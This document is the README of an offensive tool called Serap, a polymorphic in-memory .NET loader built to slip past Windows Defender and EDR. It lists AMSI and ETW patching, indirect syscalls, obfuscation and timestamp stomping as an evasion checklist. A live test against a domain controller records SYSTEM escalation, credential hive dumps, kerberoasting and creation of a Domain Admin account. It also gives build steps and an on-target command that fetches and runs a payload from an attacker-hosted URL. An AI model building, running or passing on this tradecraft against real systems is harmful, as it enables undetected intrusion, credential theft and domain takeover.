# Serap

Polymorphic native loader, Nim + C hybrid. Runs `.NET` payloads (GodPotato, Rubeus, SharpHound, Seatbelt, any .NET binary) in memory. Every build produces a different binary: proc names, compile-time string-XOR byte key, payload XOR key, output filenames, syscall stub pattern, SSN cookie, VERSIONINFO company/product strings, PE timestamp, all randomized per run.

The name is Turkish **serap** (mirage): on a static look it reads as a legit admin utility, in truth it's an in-memory `.NET` loader. The VERSIONINFO, the enriched import table, the random timestamp and the comment-free PE profile all serve that mirage.

Full writeup: [Blancos](https://echoblancos.com/tradecraft/serap-mirage-in-memory-net-loader/en)

## Features

| Topic | What it ships with |
|---|---|
| Loader PE | Native (no `.NET metadata table` at all) |
| Does AMSI scan the loader? | No (native + AMSI patched) |
| ETW/AMSI patch API | `NtProtectVirtualMemory` via indirect-gate syscall |
| Syscall opcode | Zero `0f 05` bytes in `.text` (indirect gate) |
| Syscall stub pattern | 4 variants, build-random, SSN XOR cookie, Halo's Gate resolver |
| Import table | kernel32 + msvcrt + ole32 + shell32 + user32 + version (6 DLLs, real call sites) |
| Polymorphism | Python template + Nim macros + random NASM stub + random VERSIONINFO + random timestamp |
| String obfuscation | Compile-time XOR via Nim macros, zero literal in PE |
| CLR payload execution | `winim/clr` with ICLRMetaHost -> ICorRuntimeHost -> AppDomain.Load chain |
| VERSIONINFO + manifest | Random company/product, `asInvoker` manifest |
| PE timestamp | Random between 2023-2024 |
| Build host | Linux + Nim + clang + mingw-w64 + nasm |

## Live test summary

Target: DC01, Windows Server 2025 Standard, Build 26100.1 (24H2), domain controller. Defender real-time + behavior monitoring on, Elastic Agent 8.15.3 + Elastic Endpoint 8.15.3 running.

| Test | Result |
|---|---|
| Loader file drop (SCP) | Defender realtime scan silent |
| Native GodPotato-NET4.exe run (baseline) | Quarantined, `Trojan:MSIL/Godpotato.SN!MTB` |
| GodPotato via loader -> `whoami` | NT AUTHORITY\SYSTEM reached |
| SAM + SYSTEM hive dump (`reg save`) | 49KB + 17.5MB, SYSTEM-only operation |
| Rubeus triage | Full TGT/TGS listing retrieved |
| Rubeus kerberoast | 4 kerberoastable users, RC4+AES hashes |
| Create Domain Admin as SYSTEM | `nimtest` added, Local Administrators on DC = Domain Admin |

Defender's behavioral engine wrote two alerts (`AMSI_Patch_T.B12` + `Behavior:Win32/Kekeo.A!sms`) but did not kill the process. The full chain completed.

## Legal

Use only with **written authorization**. Your own lab, a signed pentest / red-team engagement, an in-scope bug bounty, or a CTF. Anywhere else this is illegal. MIT license disclaimer applies, the author doesn't condone misuse and isn't liable for it.

## Requirements (attacker host)

Debian / Kali / Ubuntu:

```bash
sudo apt install -y clang mingw-w64 nasm python3 python3-pefile

curl https://nim-lang.org/choosenim/init.sh -sSf | sh
echo 'export PATH="$HOME/.nimble/bin:$PATH"' >> ~/.bashrc
source ~/.bashrc

nimble install -y winim
```

Syscall extraction needs a Windows DLL baseline. Pull `C:\Windows\System32\ntdll.dll` from the target and drop it in `./.lab-refs/ntdll-<build>.dll`, the generator picks it up automatically.

## Usage

### One-shot

```bash
./build.sh GodPotato-NET4.exe
```

### Manual

```bash
python3 serap.py --bin GodPotato-NET4.exe --out out
```

Each run produces something like:

```
=======================================================
  XOR key    : crpWezz5W85HekQ
  Byte key   : 0x22  (compile-time string XOR)
  Build seed : 0x48095ca91e5390c6  (polymorphic syscall stubs)
  NIM        : out/kbhvcycu.nim
  EXE        : out/kbhvcycu.exe
  XOR binary : out/yebex4jv.xor
=======================================================

[+] syscall stubs        : out/kbhvcycu.obj
[+] resource object     : out/kbhvcycu.res.o
[+] nim source written  : out/kbhvcycu.nim
[+] native PE built     : out/kbhvcycu.exe
[+] PE timestamp stomp  : ts=0x66686649 (2024-06-11)
[+] payload XOR'd       : out/yebex4jv.xor (57344 bytes)
```

### On target

```powershell
cd /path/to/output && python3 -m http.server 8090

.\kbhvcycu.exe -xor crpWezz5W85HekQ -path http://<ATTACKER_IP>:8090/yebex4jv.xor -args "-cmd" "whoami"
```

### Loader CLI flags

| Flag | Description |
|---|---|
| `-xor <key>` | Payload XOR decryption key |
| `-path <url\|file>` | HTTP URL or local file path |
| `-args <args...>` | Arguments forwarded to the target binary |
| `-b64` | Base64-decode key, path, and args |

### Python generator options

| Flag | Description |
|---|---|
| `--bin <path>` | .NET binary to XOR-encrypt (optional; without it, only the loader is produced) |
| `--out <dir>` | Output directory (default: `.`) |
| `--key <string>` | Payload XOR key (default: random) |
| `--keep-nim` | Keep the generated `.nim` after build |
| `--no-build` | Generate `.nim` only, skip `nim c` |
| `--no-resource` | Skip VERSIONINFO + manifest compilation |
| `--no-stomp` | Skip PE timestamp stomping |

## Architecture

```
serap.py (Python)
  |- random identifier map
  |- stub_gen.py           polymorphic NASM syscall stubs
  |- syscall_extract.py    SSN table from ntdll
  |- resource_gen.py       VERSIONINFO + UAC manifest
  |- pe_stomp.py           timestamp + DOS stub scrub
  |- substitute Nim template
  |- nim c (clang + mingw-w64 target)
  +- stream-XOR the payload

Serap loader (different per build)
  |- PE walker (PEB.Ldr -> export table)
  |- Benign init (CoInitializeEx, GetSystemMetrics, SHGetFolderPathW, GetFileVersionInfoSizeW)
  |- Syscall resolver (Halo's Gate neighbor scan, SSN + indirect gate gadget)
  |- ETW patch (0xC3 at EtwEventWrite)
  |- AMSI patch (AmsiScanBuffer + AmsiScanString + AmsiOpenSession, E_INVALIDARG)
  |- WinINet via dynamic resolve -> HTTP fetch
  |- XOR decrypt in memory
  +- winim/clr -> ICLRMetaHost -> ICorRuntimeHost -> Assembly.Load(byte[]) -> Invoke
```

## Evasion checklist

- No `.NET` metadata in the loader PE (native)
- Zero `DllImport` for sensitive native APIs, every one resolved at runtime via PE walker
- No sensitive string in the PE's `.rdata` (compile-time XOR byte array)
- Direct syscall through indirect gate (syscall RIP inside ntdll), zero `0f 05` bytes in `.text`
- Halo's Gate neighbor scan, works even on a hooked ntdll
- ETW + AMSI patch (E_INVALIDARG return, covering Buffer + String + OpenSession)
- 25+ identifiers randomized per build, compile-time XOR key random in 0x10..0xFE, 32-bit SSN XOR cookie random
- Payload stream-XOR'd, fetched over HTTP, never touches disk
- Nim arc GC + `--opt:size` -> binary ~145 KB
- `-fno-ident` + `-Wl,-s` -> no build-host metadata leaks into the PE
- 6 DLL imports, every one with a real call site
- VERSIONINFO + `asInvoker` manifest, random company/product
- PE timestamp random in 2023-2024, DOS stub gap zeroed

## References

- [winim](https://github.com/khchen/winim), Nim Windows API bindings + CLR hosting
- [OffensiveNim](https://github.com/byt3bl33d3r/OffensiveNim), Nim red-team examples
- [Halo's Gate](https://blog.sektor7.net/#!res/2021/halosgate.md), source for the hooked-ntdll neighbor-scan technique
